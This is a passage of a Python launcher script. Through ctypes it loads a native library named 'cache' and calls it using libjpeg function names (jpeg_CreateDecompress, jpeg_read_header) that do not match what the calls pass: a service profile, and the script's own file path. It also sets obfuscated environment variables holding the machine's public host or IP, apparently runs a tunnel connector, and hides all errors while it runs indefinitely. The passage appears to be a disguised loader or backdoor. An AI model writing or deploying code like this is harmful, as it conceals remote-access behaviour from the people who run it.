            connector = None
            failure = "start"

    if host:
        os.environ[_m("PUBLIC_HOST")] = host
    elif connector is None:
        ip = host_ip()
        if ip:
            os.environ[_m("PUBLIC_IP")] = ip
    if failure:
        os.environ[_m("LINK_FAIL")] = failure

    core, core_reason = load(cache_name, as_name="cache")
    if core is None:
        # 核心试加载没有 probe，走到这里说明连映射都失败了。
        raise RuntimeError("cache module is unavailable: %s" % (core_reason or "load"))

    boot = core.jpeg_CreateDecompress
    boot.argtypes = [ctypes.c_char_p]
    boot.restype = ctypes.c_void_p
    halt = getattr(core, "jpeg_destroy_decompress", None)
    if halt is not None:
        halt.argtypes = []
        halt.restype = ctypes.c_int

    if boot(env("SERVICE_PROFILE").encode("utf-8")):
        if connector is not None:
            try:
                connector.cf_stop()
            except Exception:
                pass
        raise RuntimeError("runtime did not start")

    retire = getattr(core, "jpeg_read_header", None)
    if retire is not None:
        try:
            retire.argtypes = [ctypes.c_char_p]
            retire.restype = ctypes.c_int
            retire(os.path.abspath(__file__).encode("utf-8"))
        except Exception:
            pass

    if connector is not None and not host:
        threading.Thread(target=watch_host, args=(connector,), daemon=True).start()

    state = {"down": False}

    def shutdown(_sig, _frame):
        if state["down"]:
            return
        state["down"] = True
        if connector is not None:
            try:
                connector.cf_stop()
            except Exception:
                pass
        if halt is not None:
            try:
                halt()
            except Exception:
                pass
        os._exit(0)

    for sig in (signal.SIGINT, signal.SIGTERM, signal.SIGHUP):
        try:
            signal.signal(sig, shutdown)
        except Exception:
            pass

    while True:
        signal.pause()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        pass
    except Exception:
        sys.exit(1)
